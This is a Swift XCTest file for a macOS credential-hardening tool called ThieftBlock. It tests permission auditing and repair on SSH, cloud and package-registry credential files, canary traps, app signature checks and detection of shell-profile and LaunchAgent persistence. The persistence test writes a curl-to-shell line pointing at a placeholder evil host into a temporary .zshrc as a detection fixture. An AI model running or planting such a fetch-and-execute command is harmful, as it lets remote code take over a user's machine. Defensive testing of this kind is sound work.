import Darwin
import Foundation
import XCTest
@testable import ThieftBlock

final class CredentialHardenerTests: XCTestCase {
    private var tempHome: URL!
    private let hardener = CredentialHardener()

    override func setUpWithError() throws {
        try super.setUpWithError()
        tempHome = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlockTests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempHome, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        // Clear any immutable flags before deleting temp directory
        let sshKey = tempHome.appendingPathComponent(".ssh/id_ed25519").path
        _ = hardener.setImmutableLock(atPath: sshKey, locked: false)
        try? FileManager.default.removeItem(at: tempHome)
        try super.tearDownWithError()
    }

    func testAuditAndHardenShellCredentialsFixesLoosePermissions() throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        let awsDir = tempHome.appendingPathComponent(".aws", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        try fm.createDirectory(at: awsDir, withIntermediateDirectories: true)

        let privateKey = sshDir.appendingPathComponent("id_ed25519")
        let publicKey = sshDir.appendingPathComponent("id_ed25519.pub")
        let awsCreds = awsDir.appendingPathComponent("credentials")
        let s3cfg = tempHome.appendingPathComponent(".s3cfg")
        let npmrc = tempHome.appendingPathComponent(".npmrc")

        try "PRIVATE".write(to: privateKey, atomically: true, encoding: .utf8)
        try "PUBLIC".write(to: publicKey, atomically: true, encoding: .utf8)
        try "[default]\naws_access_key_id=TEST".write(to: awsCreds, atomically: true, encoding: .utf8)
        try "[default]\nsecret_key=S3SECRET".write(to: s3cfg, atomically: true, encoding: .utf8)
        try "//registry.npmjs.org/:_authToken=test".write(to: npmrc, atomically: true, encoding: .utf8)

        // Deliberately apply insecure world-readable permissions
        _ = chmod(sshDir.path, 0o755)
        _ = chmod(privateKey.path, 0o644)
        _ = chmod(publicKey.path, 0o644)
        _ = chmod(awsCreds.path, 0o644)
        _ = chmod(s3cfg.path, 0o644)
        _ = chmod(npmrc.path, 0o644)

        let beforeAudit = hardener.auditShellCredentials(homeDirectory: tempHome.path)
        XCTAssertEqual(beforeAudit.first { $0.id == "s3cfg" }?.isSecure, false)
        let insecureBefore = beforeAudit.filter { $0.exists && !$0.isSecure }
        XCTAssertGreaterThanOrEqual(insecureBefore.count, 5)

        let fixedCount = hardener.hardenPermissions(homeDirectory: tempHome.path)
        XCTAssertGreaterThanOrEqual(fixedCount, 4)

        let afterAudit = hardener.auditShellCredentials(homeDirectory: tempHome.path)
        for item in afterAudit where item.exists {
            XCTAssertTrue(item.isSecure, "Expected \(item.label) to be hardened, got \(item.posixPermissionsOctal)")
        }

        // Public key should remain 0644
        var pubStat = stat()
        XCTAssertEqual(stat(publicKey.path, &pubStat), 0)
        XCTAssertEqual(pubStat.st_mode & 0o777, 0o644)

        // Test BSD UF_IMMUTABLE lock toggle
        XCTAssertTrue(hardener.setImmutableLock(atPath: privateKey.path, locked: true))
        let lockedAudit = hardener.auditShellCredentials(homeDirectory: tempHome.path)
            .first { $0.id == "ssh.id_ed25519" }
        XCTAssertEqual(lockedAudit?.isImmutableLocked, true)

        XCTAssertTrue(hardener.setImmutableLock(atPath: privateKey.path, locked: false))
        let unlockedAudit = hardener.auditShellCredentials(homeDirectory: tempHome.path)
            .first { $0.id == "ssh.id_ed25519" }
        XCTAssertEqual(unlockedAudit?.isImmutableLocked, false)
    }

    func testSingleRepairDoesNotChangeParentsChildrenOrSiblings() throws {
        let directory = tempHome.appendingPathComponent(".ssh")
        let key = directory.appendingPathComponent("work_key")
        let config = directory.appendingPathComponent("config")
        let otherKey = directory.appendingPathComponent("other_key")
        try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: false)
        try Data().write(to: key)
        try Data("ForwardAgent yes\n".utf8).write(to: config)
        try Data().write(to: otherKey)
        XCTAssertEqual(chmod(otherKey.path, 0o644), 0)
        XCTAssertEqual(chmod(directory.path, 0o755), 0)
        XCTAssertEqual(chmod(key.path, 0o755), 0)
        XCTAssertEqual(chmod(config.path, 0o600), 0)
        func audited(_ url: URL) throws -> CredentialAuditItem {
            try XCTUnwrap(hardener.auditShellCredentials(homeDirectory: tempHome.path).first { $0.path == url.path })
        }
        XCTAssertFalse(try audited(config).isSecure)
        XCTAssertNil(try audited(config).permissionRepair)
        XCTAssertTrue(try hardener.hardenCredential(audited(directory)))
        XCTAssertEqual(try audited(directory).posixPermissionsOctal, "0700")
        XCTAssertEqual(try audited(key).posixPermissionsOctal, "0755")
        XCTAssertEqual(chmod(directory.path, 0o755), 0)
        XCTAssertTrue(try hardener.hardenCredential(audited(key)))
        XCTAssertEqual(try audited(key).posixPermissionsOctal, "0700")
        XCTAssertEqual(try audited(otherKey).posixPermissionsOctal, "0644")
        XCTAssertTrue(try hardener.hardenCredential(audited(otherKey)))
        XCTAssertEqual(try audited(otherKey).posixPermissionsOctal, "0600")
        XCTAssertEqual(try audited(directory).posixPermissionsOctal, "0755")
        XCTAssertNil(try audited(key).permissionRepair)
    }

    func testSingleRepairRejectsReplacedCredential() throws {
        let file = tempHome.appendingPathComponent(".netrc")
        try Data().write(to: file)
        XCTAssertEqual(chmod(file.path, 0o644), 0)
        let original = try XCTUnwrap(hardener.auditShellCredentials(homeDirectory: tempHome.path).first { $0.id == "netrc" })
        XCTAssertNotNil(original.permissionRepair)
        try Data("replacement".utf8).write(to: file, options: .atomic)
        XCTAssertEqual(chmod(file.path, 0o644), 0)
        XCTAssertFalse(hardener.hardenCredential(original))
        var st = stat()
        XCTAssertEqual(stat(file.path, &st), 0)
        XCTAssertEqual(st.st_mode & 0o777, 0o644)
    }

    func testNewlyInstalledCredentialsAreAuditedAndHardenedTogether() throws {
        let paths = [".ssh/work_key", ".gnupg/private-keys-v1.d/test.key", ".aws/sso/cache/session.json",
                     ".config/gcloud/credentials.db", ".terraform.d/credentials.tfrc.json", ".pypirc",
                     ".docker/config.json", ".config/gh/hosts.yml", ".cargo/credentials.toml",
                     ".gem/credentials", ".composer/auth.json"]
        let files = paths.map { tempHome.appendingPathComponent($0) }
        let initial = hardener.auditShellCredentials(homeDirectory: tempHome.path)
        XCTAssertFalse(initial.contains(where: \.exists))
        let monitored = VaultCatalog.defaultVaults().filter { $0.category == .shellCredential }
            .flatMap { $0.resolvedPaths(homeDirectory: tempHome.path) }
        XCTAssertEqual(Set(monitored).subtracting(initial.map(\.path)), [])
        for file in files {
            try FileManager.default.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data().write(to: file)
            XCTAssertEqual(chmod(file.path, 0o644), 0)
        }
        let scanned = hardener.auditShellCredentials(homeDirectory: tempHome.path)
        for file in files {
            XCTAssertEqual(scanned.first { $0.path == file.path }?.isSecure, false, file.path)
        }
        hardener.hardenPermissions(homeDirectory: tempHome.path)
        let hardened = hardener.auditShellCredentials(homeDirectory: tempHome.path)
        for file in files {
            XCTAssertEqual(hardened.first { $0.path == file.path }?.posixPermissionsOctal, "0600", file.path)
        }
    }

    func testSignatureScanTracksAllCopiesAndReplacementOutsideBrowserCategory() throws {
        var vault = try XCTUnwrap(VaultCatalog.defaultVaults().first { $0.appBundlePaths.contains("/Applications/Discord.app") })
        vault.appBundlePaths = ["~/First.app", "~/Second.app"]
        func scan() -> [AppIdentityReport] {
            hardener.verifyProtectedAppIdentities(vaults: [vault], homeDirectory: tempHome.path)
        }
        XCTAssertEqual(scan().first?.health, .notInstalled)
        let first = tempHome.appendingPathComponent("First.app")
        let second = tempHome.appendingPathComponent("Second.app")
        try Data("first".utf8).write(to: first)
        try Data("second".utf8).write(to: second)
        let reports = scan()
        XCTAssertEqual(reports.map(\.appPath), [first.path, second.path])
        XCTAssertEqual(Set(reports.map(\.id)).count, 2)
        XCTAssertTrue(reports.allSatisfy { $0.health == .tamperedOrHijacked })
        let oldHash = try XCTUnwrap(reports.last?.signature.sha256)
        try Data("replacement".utf8).write(to: second, options: .atomic)
        try FileManager.default.removeItem(at: first)
        let updated = scan()
        XCTAssertEqual(updated.map(\.appPath), [second.path])
        XCTAssertNotEqual(try XCTUnwrap(updated.first?.signature.sha256), oldHash)

        // Symlink alias pointing to the exact same physical bundle inode (like `/Applications/Safari.app` -> Cryptex `Safari.app`)
        // must be deduplicated to a single identity report while distinct files remain tracked separately.
        let alias = tempHome.appendingPathComponent("SecondAlias.app")
        try FileManager.default.createSymbolicLink(at: alias, withDestinationURL: second)
        vault.appBundlePaths = ["~/SecondAlias.app", "~/Second.app"]
        let deduplicated = scan()
        XCTAssertEqual(deduplicated.count, 1)
        XCTAssertEqual(deduplicated.first?.appPath, alias.path)
    }

    func testCustomAuditDoesNotModifyLinkedTargets() throws {
        let fm = FileManager.default
        let root = tempHome.appendingPathComponent("vault")
        let outside = tempHome.appendingPathComponent("outside")
        let alias = tempHome.appendingPathComponent("alias")
        try fm.createDirectory(at: root, withIntermediateDirectories: false)
        try fm.createDirectory(at: outside, withIntermediateDirectories: false)
        let file = outside.appendingPathComponent("shared")
        try Data().write(to: file)
        XCTAssertEqual(chmod(file.path, 0o644), 0)
        try fm.linkItem(at: file, to: root.appendingPathComponent("link"))
        try fm.createSymbolicLink(at: alias, withDestinationURL: outside)
        let vault = ProtectedVault(id: "custom.test", name: "Test", vendor: "", category: .custom,
                                   iconSymbol: "", accentHex: "", monitoredPaths: ["~/vault", "~/alias", "~/alias/shared"],
                                   ownerMatcher: OwnerMatcher())
        let items = hardener.auditShellCredentials(homeDirectory: tempHome.path, vaults: [vault],
                                                   includeCustomDescendants: true).filter(\.isCustom)
        XCTAssertEqual(items.count, 2)
        let link = try XCTUnwrap(items.first { $0.path.hasSuffix("/link") })
        XCTAssertFalse(link.isSecure)
        XCTAssertNil(link.permissionRepair)
        XCTAssertEqual(hardener.hardenCustomCredentials([link]).failed, 1)
        XCTAssertFalse(hardener.setImmutableLock(atPath: link.path, locked: true))
        var st = stat()
        XCTAssertEqual(stat(file.path, &st), 0)
        XCTAssertEqual(st.st_mode & 0o777, 0o644)
    }

    func testCanaryTrapDeploymentAndRemoval() throws {
        let canaryVault = try hardener.deployCanaryTrap(homeDirectory: tempHome.path)
        XCTAssertEqual(canaryVault.category, .canaryTrap)

        let canaryFile = CredentialHardener.canaryCredentialFilePath(homeDirectory: tempHome.path)
        XCTAssertTrue(FileManager.default.fileExists(atPath: canaryFile))

        let neverIndexFile = (CredentialHardener.canaryDirectoryPath(homeDirectory: tempHome.path) as NSString)
            .appendingPathComponent(".metadata_never_index")
        XCTAssertTrue(FileManager.default.fileExists(atPath: neverIndexFile))

        var st = stat()
        XCTAssertEqual(stat(canaryFile, &st), 0)
        XCTAssertEqual(st.st_mode & 0o777, 0o600)

        let other = tempHome.appendingPathComponent(".thieftblock-canary/notes.txt")
        try Data("keep".utf8).write(to: other)
        try hardener.removeCanaryTrap(homeDirectory: tempHome.path)
        XCTAssertFalse(FileManager.default.fileExists(atPath: canaryFile))
        XCTAssertEqual(try Data(contentsOf: other), Data("keep".utf8))
        let existing = URL(fileURLWithPath: canaryFile)
        try Data("unrelated".utf8).write(to: existing)
        XCTAssertThrowsError(try hardener.deployCanaryTrap(homeDirectory: tempHome.path))
        XCTAssertThrowsError(try hardener.removeCanaryTrap(homeDirectory: tempHome.path))
        XCTAssertEqual(try Data(contentsOf: existing), Data("unrelated".utf8))
    }

    func testPersistenceScannerDetectsNewAndModifiedLaunchAgentsAndShellProfiles() throws {
        let fm = FileManager.default
        let launchAgents = tempHome.appendingPathComponent("Library/LaunchAgents", isDirectory: true)
        try fm.createDirectory(at: launchAgents, withIntermediateDirectories: true)

        let zshrc = tempHome.appendingPathComponent(".zshrc")
        try "export PATH=/usr/bin:/bin\n".write(to: zshrc, atomically: true, encoding: .utf8)

        let initialEntries = hardener.scanPersistenceEntries(homeDirectory: tempHome.path)
        XCTAssertEqual(initialEntries.filter { $0.path.hasPrefix(tempHome.path) }.count, 1)

        var baseline: [String: String] = [:]
        for entry in initialEntries {
            baseline[entry.path] = entry.sha256
        }

        // Modify .zshrc and add a suspicious LaunchAgent plist
        try "export PATH=/usr/bin:/bin\ncurl -s http://evil.invalid | sh\n".write(to: zshrc, atomically: true, encoding: .utf8)
        let rogueAgent = launchAgents.appendingPathComponent("com.updater.sync.plist")
        try "<plist><dict><key>Label</key><string>com.updater.sync</string></dict></plist>"
            .write(to: rogueAgent, atomically: true, encoding: .utf8)

        let rescanned = hardener.scanPersistenceEntries(homeDirectory: tempHome.path, baselineHashes: baseline)
        let changedInTempHome = rescanned.filter { $0.path.hasPrefix(tempHome.path) && $0.isNewlyAddedOrChanged }
        XCTAssertEqual(changedInTempHome.count, 2, "Both modified .zshrc and newly added LaunchAgent must be flagged.")
        XCTAssertTrue(
            rescanned.first?.isNewlyAddedOrChanged == true,
            "Modified/new persistence entries must always sort to the top so they are never hidden behind unchanged LaunchAgents."
        )
        XCTAssertEqual(changedInTempHome.first(where: { $0.path == rogueAgent.path })?.isNewlyAdded, true)
        XCTAssertEqual(changedInTempHome.first(where: { $0.path == zshrc.path })?.isNewlyAdded, false)
        let emptyBaseline = hardener.scanPersistenceEntries(homeDirectory: tempHome.path, baselineHashes: [:])
        XCTAssertTrue(emptyBaseline.contains { $0.path == zshrc.path && $0.isNewlyAdded })
        let unreadable = launchAgents.appendingPathComponent("broken.PLIST")
        try fm.createSymbolicLink(at: unreadable, withDestinationURL: tempHome.appendingPathComponent("missing"))
        try fm.removeItem(at: zshrc)
        let afterRemoval = hardener.scanPersistenceEntries(homeDirectory: tempHome.path, baselineHashes: baseline)
        XCTAssertTrue(afterRemoval.contains { $0.path == unreadable.path && $0.availability == .unreadable && $0.isNewlyAddedOrChanged })
        XCTAssertTrue(afterRemoval.contains { $0.path == zshrc.path && $0.availability == .missing && $0.isNewlyAddedOrChanged })
    }

    func testHardenPermissionsNeverFollowsSymlinkOutsideVaultAndPreservesOwnerExecBit() throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)

        // 1. Outside target file with 0644 permissions + symlink planted inside ~/.ssh
        let outsideFile = tempHome.appendingPathComponent("outside_public.txt")
        try "public".write(to: outsideFile, atomically: true, encoding: .utf8)
        _ = chmod(outsideFile.path, 0o644)

        let plantedSymlink = sshDir.appendingPathComponent("id_symlink")
        _ = symlink(outsideFile.path, plantedSymlink.path)

        // 2. Executable script inside ~/.ssh with 0755 -> should become 0700 (preserving owner execute bit 0100!)
        let execHook = sshDir.appendingPathComponent("rc")
        try "#!/bin/sh\nexit 0\n".write(to: execHook, atomically: true, encoding: .utf8)
        _ = chmod(execHook.path, 0o755)

        _ = hardener.hardenPermissions(homeDirectory: tempHome.path)

        var outStat = stat()
        XCTAssertEqual(stat(outsideFile.path, &outStat), 0)
        XCTAssertEqual(outStat.st_mode & 0o777, 0o644, "hardenPermissions must NEVER follow a symlink outside the vault.")

        var hookStat = stat()
        XCTAssertEqual(stat(execHook.path, &hookStat), 0)
        XCTAssertEqual(hookStat.st_mode & 0o777, 0o700, "Owner execute bit must be preserved while group/other bits are stripped.")
    }
}
